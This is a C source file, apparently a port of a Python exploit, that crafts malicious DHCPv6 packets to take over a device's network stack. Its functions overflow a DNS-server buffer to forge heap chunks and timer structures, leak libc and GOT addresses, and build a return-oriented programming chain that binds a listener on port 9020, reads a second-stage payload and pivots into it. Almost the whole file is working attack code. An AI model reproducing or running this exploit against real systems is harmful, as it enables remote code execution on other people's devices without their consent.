#include "bp_packets.h"
#include <string.h>

/* ── low-level option/message helpers ── */
void bp_dhcp6_option(bp_buf *b, uint16_t type, const void *data, size_t len) {
    bp_be16(b, type);
    bp_be16(b, (uint16_t)len);
    if (len) bp_append(b, data, len);
}

void bp_server_duid(uint8_t out[14]) {
    static const uint8_t d[14] = {0x00,0x01,0x00,0x01,0x18,0x00,0x05,0x00,
                                  0xDE,0xAD,0xBE,0xEF,0xCA,0xFE};
    memcpy(out, d, 14);
}

static void msg_header(bp_buf *b, uint8_t msg_type, const uint8_t txid[3]) {
    bp_u8(b, msg_type);
    bp_append(b, txid, 3);
}

/* std_options() from exploit.py (fe80:: link-local IA_ADDR). */
static void std_options(bp_buf *b, const uint8_t *cid, size_t cid_len,
                        const uint8_t iaid[4]) {
    uint8_t duid[14]; bp_server_duid(duid);
    bp_dhcp6_option(b, BP_OPT_CLIENTID, cid, cid_len);
    bp_dhcp6_option(b, BP_OPT_SERVERID, duid, 14);

    bp_buf ia; bp_buf_init(&ia);
    bp_append(&ia, iaid, 4);
    bp_be32(&ia, 3600); bp_be32(&ia, 5400);
    bp_be16(&ia, BP_OPT_IA_ADDR); bp_be16(&ia, 24);
    static const uint8_t ll[] = {0xfe,0x80,0,0, 0,0,0,0, 0,0,0,0, 0,0,0,0,
                                 0,0,0,1};
    bp_append(&ia, ll, sizeof(ll));
    bp_be32(&ia, 300); bp_be32(&ia, 600);
    bp_dhcp6_option(b, BP_OPT_IA_NA, ia.data, ia.len);
    bp_buf_free(&ia);

    uint8_t st[2]; bp_wbe16(st, 0);
    bp_dhcp6_option(b, BP_OPT_STATUS, st, 2);
}

/* alignment_pad(pos): append the 0x7FFC pad option when needed. */
static void alignment_pad(bp_buf *b, size_t pos) {
    size_t pad_len = (8 - (pos % 8)) % 8;
    if (pad_len >= 4) {
        uint8_t z[4] = {0};
        bp_dhcp6_option(b, 0x7FFC, z, pad_len - 4);
    }
}

static size_t std_len(const uint8_t *cid, size_t cid_len, const uint8_t iaid[4]) {
    bp_buf t; bp_buf_init(&t);
    std_options(&t, cid, cid_len, iaid);
    size_t n = t.len; bp_buf_free(&t);
    return n;
}

static size_t pad_len_for(size_t pos) {
    size_t pl = (8 - (pos % 8)) % 8;
    return pl >= 4 ? pl : 0;
}

size_t bp_compute_chunk_off(const uint8_t *cid, size_t cid_len) {
    uint8_t iaid[4] = {0,0,0,1};  /* iaid does not affect std option sizes */
    size_t s = std_len(cid, cid_len, iaid);
    size_t pos = 4 + s;
    pos += pad_len_for(pos);
    return pos + 4;
}

/* dns_overflow_opts(FAKE_USER): 9 DNS options overflowing the 16-entry buffer. */
static void dns_overflow(bp_buf *b, uint64_t fake_user) {
    for (int i = 0; i < 9; i++) {
        uint8_t data[32];
        memset(data, 0, sizeof(data));
        if (i < 8) {
            data[0]=0x20; data[1]=0x01; data[2]=0x0d; data[3]=0x20;
            bp_wbe16(data + 4, (uint16_t)(i + 1));
            data[14]=0x00; data[15]=0x01;
            /* s2 = 16 zeros (already) */
        } else {
            data[0]=0x20; data[1]=0x01; data[2]=0x0d; data[3]=0xb8;
            bp_wbe16(data + 4, 9);
            data[14]=0x00; data[15]=0x01;
            bp_wbe32(data + 16, (uint32_t)(fake_user & 0xFFFFFFFF));
            bp_wbe32(data + 20, (uint32_t)((fake_user >> 32) & 0xFFFFFFFF));
            /* bytes 24..31 zero */
        }
        bp_dhcp6_option(b, BP_OPT_DNS_SERVERS, data, 32);
    }
}

/* ── parsing ── */
int bp_dhcp6_find_opt(const uint8_t *pkt, size_t len, uint16_t type,
                      const uint8_t **opt_out, size_t *optlen_out) {
    if (len < 4) return 0;
    size_t off = 4;
    while (off + 4 <= len) {
        uint16_t ot = bp_rbe16(pkt + off);
        uint16_t ol = bp_rbe16(pkt + off + 2);
        off += 4;
        if (off + ol > len) break;
        if (ot == type) { *opt_out = pkt + off; *optlen_out = ol; return 1; }
        off += ol;
    }
    return 0;
}

int bp_extract_ia_addr(const uint8_t *pkt, size_t len, uint8_t addr_out[16],
                       uint32_t *pref, uint32_t *valid) {
    const uint8_t *ia; size_t ialen;
    if (!bp_dhcp6_find_opt(pkt, len, BP_OPT_IA_NA, &ia, &ialen)) return 0;
    size_t pos = 12;
    while (pos + 4 <= ialen) {
        uint16_t st = bp_rbe16(ia + pos);
        uint16_t sl = bp_rbe16(ia + pos + 2);
        if (st == BP_OPT_IA_ADDR && sl >= 24 && pos + 4 + 24 <= ialen) {
            memcpy(addr_out, ia + pos + 4, 16);
            *pref  = bp_rbe32(ia + pos + 20);
            *valid = bp_rbe32(ia + pos + 24);
            return 1;
        }
        pos += 4 + sl;
    }
    return 0;
}

void bp_extract_iaid(const uint8_t *pkt, size_t len, uint8_t iaid_out[4]) {
    const uint8_t *ia; size_t ialen;
    if (bp_dhcp6_find_opt(pkt, len, BP_OPT_IA_NA, &ia, &ialen) && ialen >= 4) {
        memcpy(iaid_out, ia, 4);
    } else {
        iaid_out[0]=0; iaid_out[1]=0; iaid_out[2]=0; iaid_out[3]=1;
    }
}

uint64_t bp_derive_N(const uint8_t addr[16], uint32_t pref, uint32_t valid,
                     const bp_scenet_t *sn) {
    /* fd_lo = LE32 of addr[12:16]; fd_hi = BE pref reinterpreted as native u32. */
    uint32_t fd_lo = bp_rle32(addr + 12);
    uint8_t tmp[4];
    bp_wbe32(tmp, pref);  uint32_t fd_hi = bp_rle32(tmp);
    uint64_t fd = ((uint64_t)fd_hi << 32) | fd_lo;
    bp_wbe32(tmp, valid); uint32_t bk_lo = bp_rle32(tmp);
    uint64_t bk = ((uint64_t)fd_hi << 32) | bk_lo;

    uint64_t N = bk - sn->buf_hdr;
    if (sn->n_align && (N % sn->n_align) != 0) return 0;
    if (!(sn->n_range_lo <= N && N <= sn->n_range_hi)) return 0;
    uint64_t fd_off = fd - N;
    if (!(sn->pool_start <= fd_off && fd_off <= sn->pool_end)) return 0;
    return N;
}

int bp_validate_base(uint64_t base) {
    if (base % 0x4000 != 0) return 0;
    if (!(0x800000000ULL <= base && base <= 0x840000000ULL)) return 0;
    return 1;
}

int bp_extract_lc_lk(const uint8_t *pkt, size_t len, const bp_fw_t *f,
                     uint64_t *LC_out, uint64_t *LK_out) {
    const uint8_t *sid; size_t sidlen;
    if (!bp_dhcp6_find_opt(pkt, len, BP_OPT_SERVERID, &sid, &sidlen)) return 0;
    if (sidlen < 22) return 0;
    uint64_t memset_addr = bp_rle64(sid + 6);
    uint64_t close_addr  = bp_rle64(sid + 6 + 8);

    uint64_t LC = memset_addr - f->lc->memset_entry;
    uint64_t LK = 0; int found = 0;
    static const uint64_t cand[] = {0x440, 0x490, 0x480, 0x450, 0x400};
    for (int i = 0; i < 5; i++) {
        uint64_t c = close_addr - cand[i];
        if (c % 0x4000 == 0 && 0x800000000ULL <= c && c <= 0x840000000ULL) {
            LK = c; found = 1; break;
        }
    }
    if (!found) LK = (close_addr - f->lk->close_entry) & ~0x3FFFULL;
    *LC_out = LC; *LK_out = LK;
    return 1;
}

/* ── Exchange 1 ── */
void bp_craft_oob_advertise(bp_buf *out, const uint8_t txid[3],
                            const uint8_t *cid, size_t cid_len,
                            const uint8_t iaid[4]) {
    size_t non_pad = 4 + (4 + cid_len) + 18 + 4 + 4 + 8 + 4 + 4 + 8;
    size_t pad_data = (2044 > non_pad) ? (2044 - non_pad) : 0;

    bp_buf ia; bp_buf_init(&ia);
    bp_append(&ia, iaid, 4);
    bp_be32(&ia, 3600); bp_be32(&ia, 5400);
    bp_be16(&ia, 0xFFFF); bp_be16(&ia, (uint16_t)pad_data);
    bp_zeros(&ia, pad_data);
    bp_be16(&ia, BP_OPT_IA_ADDR); bp_be16(&ia, 24);
    static const uint8_t gaddr[] = {0x20,0x01,0x0d,0xb8,0,0,0,0};
    bp_append(&ia, gaddr, 8);

    uint8_t duid[14]; bp_server_duid(duid);
    bp_buf opts; bp_buf_init(&opts);
    bp_dhcp6_option(&opts, BP_OPT_CLIENTID, cid, cid_len);
    bp_dhcp6_option(&opts, BP_OPT_SERVERID, duid, 14);
    bp_dhcp6_option(&opts, BP_OPT_IA_NA, ia.data, ia.len);

    msg_header(out, BP_DHCP6_ADVERTISE, txid);
    bp_append(out, opts.data, opts.len);
    bp_buf_free(&ia); bp_buf_free(&opts);
}

void bp_craft_short_reply(bp_buf *out, const uint8_t txid[3],
                          const uint8_t *cid, size_t cid_len,
                          const uint8_t iaid[4], uint32_t lifetime) {
    bp_buf ia; bp_buf_init(&ia);
    bp_append(&ia, iaid, 4);
    bp_be32(&ia, 1); bp_be32(&ia, 2);
    bp_be16(&ia, BP_OPT_IA_ADDR); bp_be16(&ia, 24);
    static const uint8_t a[] = {0x20,0x01,0x0d,0xb8, 0,0,0,0, 0,0,0,0,
                                0,0,0,0, 0,0,0,1};
    bp_append(&ia, a, sizeof(a));
    bp_be32(&ia, lifetime > 1 ? lifetime - 1 : 1);
    bp_be32(&ia, lifetime);

    uint8_t duid[14]; bp_server_duid(duid);
    bp_buf opts; bp_buf_init(&opts);
    bp_dhcp6_option(&opts, BP_OPT_CLIENTID, cid, cid_len);
    bp_dhcp6_option(&opts, BP_OPT_SERVERID, duid, 14);
    bp_dhcp6_option(&opts, BP_OPT_IA_NA, ia.data, ia.len);
    uint8_t st[2]; bp_wbe16(st, 0);
    bp_dhcp6_option(&opts, BP_OPT_STATUS, st, 2);

    msg_header(out, BP_DHCP6_REPLY, txid);
    bp_append(out, opts.data, opts.len);
    bp_buf_free(&ia); bp_buf_free(&opts);
}

/* session_write helper used by the GOT-leak packet. */
static void session_write(bp_buf *pkt, size_t chunk_off, size_t off,
                          const void *data, size_t n) {
    size_t p = chunk_off + off;
    if (p + n <= pkt->len) bp_set_bytes(pkt, p, data, n);
}

void bp_craft_got_leak_direct(bp_buf *out, const bp_fw_t *f, uint64_t N,
                              const uint8_t txid[3], const uint8_t *cid,
                              size_t cid_len, const uint8_t iaid[4],
                              bp_gotleak_t *info) {
    const bp_scenet_t *sn = f->sn;
    uint64_t BUF = N + sn->buf_recv;
    uint64_t TMR6 = N + sn->timer_mgr;

    bp_buf sopt; bp_buf_init(&sopt);
    std_options(&sopt, cid, cid_len, iaid);
    size_t pos = 4 + sopt.len;
    bp_buf padb; bp_buf_init(&padb);
    alignment_pad(&padb, pos);
    pos += padb.len;

    size_t chunk_off = pos + 4;
    uint64_t CHUNK = BUF + chunk_off;
    uint64_t FAKE_USER = CHUNK + 0x18;

    size_t t1_off = chunk_off + 56 + 4;
    uint64_t T1 = BUF + t1_off;
    size_t t2_off = t1_off + 48 + 4;
    uint64_t T2 = BUF + t2_off;
    size_t nt_off = t2_off + 48 + 4;
    uint64_t NT = BUF + nt_off;

    size_t timer2_callback_off = t2_off + 24;
    size_t timer2_arg_off = t2_off + 32;

    uint8_t fake_chunk[56]; memset(fake_chunk, 0, 56);
    bp_wle64(fake_chunk + 0, TMR6 - 8);
    bp_wle64(fake_chunk + 8, T1);
    bp_wle64(fake_chunk + 24, BUF + 0x600);
    bp_wle64(fake_chunk + 32, BUF + 0x700);

    uint64_t t1_callback = N + sn->build_request;

    uint8_t timer1[48]; memset(timer1, 0, 48);
    bp_wle64(timer1 + 0, T2);
    bp_wle64(timer1 + 8, T2);
    bp_wle64(timer1 + 16, 0);
    bp_wle64(timer1 + 24, t1_callback);
    bp_wle64(timer1 + 32, CHUNK);

    uint8_t timer2[48]; memset(timer2, 0, 48);
    bp_wle64(timer2 + 0, NT);
    bp_wle64(timer2 + 8, NT);
    bp_wle64(timer2 + 16, 0x0000FFFFFFFFFFFFULL);
    bp_wle64(timer2 + 24, N + sn->sendnotif);
    bp_wle64(timer2 + 32, CHUNK);

    uint8_t null_tmr[48]; memset(null_tmr, 0, 48);
    bp_wle64(null_tmr + 0, 0);
    bp_wle64(null_tmr + 8, T2);
    bp_wle64(null_tmr + 16, 0xFFFFFFFFFFFFFFFFULL);

    bp_buf opts; bp_buf_init(&opts);
    bp_append(&opts, sopt.data, sopt.len);
    bp_append(&opts, padb.data, padb.len);
    bp_dhcp6_option(&opts, 0x7FFD, fake_chunk, 56);
    bp_dhcp6_option(&opts, 0x7FFE, timer1, 48);
    bp_dhcp6_option(&opts, 0x7FF0, timer2, 48);
    bp_dhcp6_option(&opts, 0x7FF1, null_tmr, 48);
    dns_overflow(&opts, FAKE_USER);

    size_t min_len = chunk_off + 0x628;
    size_t cur_len = 4 + opts.len;
    if (cur_len < min_len) {
        size_t ext = min_len - cur_len;
        uint8_t z = 0;
        /* option(0x7FF2, zeros(max(ext-4,0))) */
        bp_be16(&opts, 0x7FF2);
        bp_be16(&opts, (uint16_t)(ext > 4 ? ext - 4 : 0));
        for (size_t i = 0; i + 4 < ext; i++) bp_append(&opts, &z, 1);
    }

    msg_header(out, BP_DHCP6_ADVERTISE, txid);
    bp_append(out, opts.data, opts.len);

    uint8_t qb[8], ib[4], hb[2], bb[1];
    bp_wle64(qb, N + sn->got_memset);           session_write(out, chunk_off, 0x348, qb, 8);
    bp_wle32(ib, 0xAABBCC);                      session_write(out, chunk_off, 0x370, ib, 4);
    bp_wle16(hb, 22);                            session_write(out, chunk_off, 0x396, hb, 2);
    bb[0] = 2;                                   session_write(out, chunk_off, 0x39E, bb, 1);
    bp_wbe32(ib, 1);                             session_write(out, chunk_off, 0x3A0, ib, 4);
    bp_wle64(qb, 300);                           session_write(out, chunk_off, 0x3C8, qb, 8);
    bp_wle64(qb, 600);                           session_write(out, chunk_off, 0x3D0, qb, 8);
    bp_wle64(qb, 0);                             session_write(out, chunk_off, 0x3D8, qb, 8);
    bp_wle32(ib, 2);                             session_write(out, chunk_off, 0x620, ib, 4);
    bp_wle32(ib, 0);                             session_write(out, chunk_off, 0x66C, ib, 4);
    bp_wle64(qb, 0);                             session_write(out, chunk_off, 0x000, qb, 8);
    bp_wle32(ib, 1);                             session_write(out, chunk_off, 0x014, ib, 4);
    if (chunk_off + 56 <= out->len) bp_set_bytes(out, chunk_off, fake_chunk, 56);

    if (info) {
        info->timer2_cb_off = timer2_callback_off;
        info->timer2_arg_off = timer2_arg_off;
        info->t2_off = t2_off;
        memcpy(info->t2_next_prev_exp, timer2, 24);
        info->nt_off = nt_off;
        memcpy(info->nt_data, null_tmr, 48);
    }

    bp_buf_free(&sopt); bp_buf_free(&padb); bp_buf_free(&opts);
}

void bp_craft_rop_overwrite(bp_buf *out, const bp_fw_t *f, uint64_t N,
                            uint64_t LC, uint64_t LK, size_t chunk_off,
                            size_t timer2_cb_off, size_t timer2_arg_off,
                            const uint8_t txid[3], const uint8_t *cid,
                            size_t cid_len, const uint8_t iaid[4],
                            const bp_gotleak_t *preserve) {
    const bp_scenet_t *sn = f->sn;
    const bp_lc_t *lc = f->lc;
    const bp_lk_t *lk = f->lk;

    uint64_t BUF = N + sn->buf_recv;
    uint64_t INNER_BASE = BUF + chunk_off;
    size_t inner_chunk_off = bp_compute_chunk_off(cid, cid_len);
    (void)inner_chunk_off;

    uint64_t LC_PIVOT = LC + lc->pivot;
    uint64_t POP_RDI = LC + lc->pop_rdi;
    uint64_t POP_RSI = LC + lc->pop_rsi;
    /* exploit.craft_rop_overwrite uses _lc.get('pop_rdx', 0): firmwares without
     * a pop rdx gadget (4.xx/5.xx) get LC+0 here. Those versions can't run the
     * TCP-pivot ROP anyway (README: 4.03-6.50 is RCE+leak only), but we match
     * the Python byte-for-byte. */
    uint64_t POP_RDX = LC + (bp_present(lc->pop_rdx) ? lc->pop_rdx : 0);
    uint64_t POP_RCX = LC + lc->pop_rcx;
    uint64_t STORE_RAX = LC + lc->store;
    uint64_t RET_NOP = LC + lc->pop_rdi + 1;
    uint64_t PIVOT = LC_PIVOT;

    uint64_t STRUCT_PTR = INNER_BASE + BP_DS_OFF;
    size_t rop_offset = 0x214;
    uint64_t rop_start = STRUCT_PTR + rop_offset;

    uint64_t PLT_SOCKETEX_ = N + sn->plt_socketex;
    uint64_t PLT_BIND_ = N + sn->plt_bind;
    uint64_t PLT_LISTEN_ = N + sn->plt_listen;
    uint64_t PLT_ACCEPT_ = N + sn->plt_accept;
    uint64_t PLT_READ_ = N + sn->plt_read;
    uint64_t PLT_IOCTL_ = N + sn->plt_ioctl;
    uint64_t PLT_USLEEP_ = N + sn->plt_usleep;

    uint64_t FIONBIO_PTR = BUF + 0x1100;
    uint64_t SOCKADDR = STRUCT_PTR + 0x110;
    uint64_t SOCK_NAME = STRUCT_PTR;
    uint64_t CONN_FD_LOC = BUF + 0x1000;

    bp_buf rop; bp_buf_init(&rop);
    bp_le64(&rop, 0);  /* first entry consumed by LC_PIVOT's pop rdi;ret */

    if (bp_present(lk->mov_r8_rbx_call_r14)) {
        bp_le64(&rop, LK + lk->pop_rbx_r14);
        bp_le64(&rop, 0);
        bp_le64(&rop, POP_RDI);
        bp_le64(&rop, LK + lk->mov_r8_rbx_call_r14);
    } else {
        uint64_t POP_RAX = LC + lc->pop_rax;
        bp_le64(&rop, LC + lc->pop_rbx_r14);
        bp_le64(&rop, 0);
        bp_le64(&rop, 0);
        bp_le64(&rop, POP_RAX);
        bp_le64(&rop, POP_RDI);
        bp_le64(&rop, LC + lc->mov_r8_rbx_call_rax);
    }
    bp_le64(&rop, POP_RDI); bp_le64(&rop, SOCK_NAME);
    bp_le64(&rop, POP_RSI); bp_le64(&rop, 2);
    bp_le64(&rop, POP_RDX); bp_le64(&rop, 1);
    bp_le64(&rop, POP_RCX); bp_le64(&rop, 0);
    bp_le64(&rop, PLT_SOCKETEX_);

    size_t S_IOCTL = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0); bp_le64(&rop, STORE_RAX);
    size_t S_BIND = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0); bp_le64(&rop, STORE_RAX);
    size_t S_LISTEN = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0); bp_le64(&rop, STORE_RAX);
    size_t S_ACCEPT = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0); bp_le64(&rop, STORE_RAX);

    bp_le64(&rop, RET_NOP);
    size_t F_IOCTL = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0);
    bp_le64(&rop, POP_RSI); bp_le64(&rop, 0x8004667E);
    bp_le64(&rop, POP_RDX); bp_le64(&rop, FIONBIO_PTR);
    bp_le64(&rop, PLT_IOCTL_);

    bp_le64(&rop, RET_NOP);
    size_t F_BIND = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0);
    bp_le64(&rop, POP_RSI); bp_le64(&rop, SOCKADDR);
    bp_le64(&rop, POP_RDX); bp_le64(&rop, 16);
    bp_le64(&rop, PLT_BIND_);
    bp_le64(&rop, RET_NOP);
    size_t F_LISTEN = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0);
    bp_le64(&rop, POP_RSI); bp_le64(&rop, 1);
    bp_le64(&rop, PLT_LISTEN_);

    bp_le64(&rop, POP_RDI); bp_le64(&rop, 100000);
    bp_le64(&rop, PLT_USLEEP_);

    size_t F_ACCEPT = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0);
    bp_le64(&rop, POP_RSI); bp_le64(&rop, 0);
    bp_le64(&rop, POP_RDX); bp_le64(&rop, 0);
    bp_le64(&rop, PLT_ACCEPT_);
    size_t S_READ = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0); bp_le64(&rop, STORE_RAX);
    bp_le64(&rop, POP_RDI); bp_le64(&rop, CONN_FD_LOC); bp_le64(&rop, STORE_RAX);
    bp_le64(&rop, RET_NOP);
    size_t F_READ = rop.len + 8;
    bp_le64(&rop, POP_RDI); bp_le64(&rop, 0);
    bp_le64(&rop, POP_RSI); bp_le64(&rop, BUF);
    bp_le64(&rop, POP_RDX); bp_le64(&rop, 0x500);
    bp_le64(&rop, PLT_READ_);
    bp_le64(&rop, POP_RDI); bp_le64(&rop, BUF);
    bp_le64(&rop, PIVOT);

    bp_set_le64(&rop, S_IOCTL, rop_start + F_IOCTL);
    bp_set_le64(&rop, S_BIND, rop_start + F_BIND);
    bp_set_le64(&rop, S_LISTEN, rop_start + F_LISTEN);
    bp_set_le64(&rop, S_ACCEPT, rop_start + F_ACCEPT);
    bp_set_le64(&rop, S_READ, rop_start + F_READ);

    uint64_t func_ptr = LC_PIVOT;
    const char *message = "CONNECT 9020";

    size_t ds_end = chunk_off + BP_DS_OFF + 0x210 + 8;
    size_t rop_end = chunk_off + BP_DS_OFF + rop_offset + rop.len + 8;
    size_t t2arg_end = timer2_arg_off + 8;
    size_t total = ds_end > rop_end ? ds_end : rop_end;
    if (t2arg_end > total) total = t2arg_end;

    bp_resize_zero(out, total);

    out->data[chunk_off] = 0x02;
    bp_set_bytes(out, chunk_off + 1, txid, 3);

    size_t chunk_outer = chunk_off + inner_chunk_off;
    if (chunk_outer + 8 <= out->len) bp_set_le64(out, chunk_outer, 0);

    if (preserve) {
        size_t t2o = preserve->t2_off;
        bp_set_bytes(out, t2o, preserve->t2_next_prev_exp, 16);  /* next+prev */
        bp_set_le64(out, t2o + 16, 0);                            /* expiry = 0 */
        bp_set_bytes(out, preserve->nt_off, preserve->nt_data, 48);
    }
    bp_set_le64(out, timer2_cb_off, N + sn->dispatcher);
    bp_set_le64(out, timer2_arg_off, STRUCT_PTR);

    size_t sa = chunk_off + BP_DS_OFF + 0x110;
    out->data[sa] = 16;
    out->data[sa + 1] = 2;
    bp_set_be16(out, sa + 2, 9020);
    bp_set_le32(out, sa + 4, 0);

    size_t ds_outer = chunk_off + BP_DS_OFF;
    size_t mlen = strlen(message) + 1;
    bp_set_bytes(out, ds_outer, message, mlen);
    bp_set_le64(out, ds_outer + 0x38, rop_start);

    bp_set_bytes(out, ds_outer + rop_offset, rop.data, rop.len);

    bp_set_le32(out, ds_outer + 0x1c0, 0);
    bp_set_le32(out, ds_outer + 0x1d4, 0);
    bp_set_le32(out, ds_outer + 0x1e8, 0);
    bp_set_le32(out, ds_outer + 0x200, 1);
    bp_set_le32(out, ds_outer + 0x204, 3);
    bp_set_le64(out, ds_outer + 0x208, func_ptr);

    bp_buf_free(&rop);
}

/* poc.craft_exploit — notification-only chain. */
void bp_craft_exploit_notif(bp_buf *out, const bp_fw_t *f, uint64_t N,
                            const uint8_t txid[3], const uint8_t *cid,
                            size_t cid_len, const uint8_t iaid[4],
                            const char *message) {
    const bp_scenet_t *sn = f->sn;
    uint64_t BUF = N + sn->buf_recv;
    uint64_t TMR6 = N + sn->timer_mgr;
    uint64_t DISP = N + sn->dispatcher;
    uint64_t FUNC = N + sn->sendnotif;
    uint64_t STRUCT_PTR = BUF + BP_DS_OFF;

    uint8_t duid[14]; bp_server_duid(duid);
    bp_buf opt_cid; bp_buf_init(&opt_cid);
    bp_dhcp6_option(&opt_cid, BP_OPT_CLIENTID, cid, cid_len);
    bp_buf opt_sid; bp_buf_init(&opt_sid);
    bp_dhcp6_option(&opt_sid, BP_OPT_SERVERID, duid, 14);

    /* ia_data (global-unicast 2001:db8::1). */
    bp_buf ia; bp_buf_init(&ia);
    bp_append(&ia, iaid, 4);
    bp_be32(&ia, 3600); bp_be32(&ia, 5400);
    bp_be16(&ia, BP_OPT_IA_ADDR); bp_be16(&ia, 24);
    static const uint8_t ga[] = {0x20,0x01,0x0d,0xb8, 0,0,0,0, 0,0,0,0,
                                 0,0,0,0, 0,0,0,1};
    bp_append(&ia, ga, sizeof(ga));
    bp_be32(&ia, 300); bp_be32(&ia, 600);
    bp_buf opt_ia; bp_buf_init(&opt_ia);
    bp_dhcp6_option(&opt_ia, BP_OPT_IA_NA, ia.data, ia.len);
    uint8_t stb[2]; bp_wbe16(stb, 0);
    bp_buf opt_st; bp_buf_init(&opt_st);
    bp_dhcp6_option(&opt_st, BP_OPT_STATUS, stb, 2);

    bp_buf std; bp_buf_init(&std);
    bp_append(&std, opt_cid.data, opt_cid.len);
    bp_append(&std, opt_sid.data, opt_sid.len);
    bp_append(&std, opt_ia.data, opt_ia.len);
    bp_append(&std, opt_st.data, opt_st.len);

    size_t pos = 4 + std.len;
    bp_buf padb; bp_buf_init(&padb);
    alignment_pad(&padb, pos);
    pos += padb.len;

    size_t chunk_off = pos + 4;
    uint64_t CHUNK = BUF + chunk_off;
    uint64_t FAKE_USER = CHUNK + 0x18;

    size_t t1_off = chunk_off + 56 + 4;
    uint64_t T1 = BUF + t1_off;
    size_t nt_off = t1_off + 48 + 4;
    uint64_t NT = BUF + nt_off;

    uint8_t fake_chunk[56]; memset(fake_chunk, 0, 56);
    bp_wle64(fake_chunk + 0, TMR6 - 8);
    bp_wle64(fake_chunk + 8, T1);
    bp_wle64(fake_chunk + 24, BUF + 0x600);
    bp_wle64(fake_chunk + 32, BUF + 0x700);

    uint8_t timer1[48]; memset(timer1, 0, 48);
    bp_wle64(timer1 + 8, NT);
    bp_wle64(timer1 + 16, 0);
    bp_wle64(timer1 + 24, DISP);
    bp_wle64(timer1 + 32, STRUCT_PTR);

    uint8_t null_tmr[48]; memset(null_tmr, 0, 48);
    bp_wle64(null_tmr + 16, 0xFFFFFFFFFFFFFFFFULL);

    bp_buf opts; bp_buf_init(&opts);
    bp_append(&opts, std.data, std.len);
    bp_append(&opts, padb.data, padb.len);
    bp_dhcp6_option(&opts, 0x7FFD, fake_chunk, 56);
    bp_dhcp6_option(&opts, 0x7FFE, timer1, 48);
    bp_dhcp6_option(&opts, 0x7FF0, null_tmr, 48);
    dns_overflow(&opts, FAKE_USER);

    size_t base_len = 4 + opts.len;
    size_t target_len = BP_DS_OFF + 0x210 + 8;
    if (target_len > base_len) {
        size_t ext_needed = target_len - base_len;
        if (ext_needed > 4) {
            bp_be16(&opts, 0x7FF1);
            bp_be16(&opts, (uint16_t)(ext_needed - 4));
            bp_zeros(&opts, ext_needed - 4);
        }
    }

    msg_header(out, BP_DHCP6_ADVERTISE, txid);
    bp_append(out, opts.data, opts.len);

    size_t mlen = strlen(message) + 1;
    if (BP_DS_OFF + mlen <= out->len) bp_set_bytes(out, BP_DS_OFF, message, mlen);
    bp_set_le32(out, BP_DS_OFF + 0x1c0, 0);
    bp_set_le32(out, BP_DS_OFF + 0x1d4, 0);
    bp_set_le32(out, BP_DS_OFF + 0x1e8, 0);
    bp_set_le32(out, BP_DS_OFF + 0x200, 1);
    bp_set_le32(out, BP_DS_OFF + 0x204, 3);
    bp_set_le64(out, BP_DS_OFF + 0x208, FUNC);

    bp_buf_free(&opt_cid); bp_buf_free(&opt_sid); bp_buf_free(&ia);
    bp_buf_free(&opt_ia); bp_buf_free(&opt_st); bp_buf_free(&std);
    bp_buf_free(&padb); bp_buf_free(&opts);
}
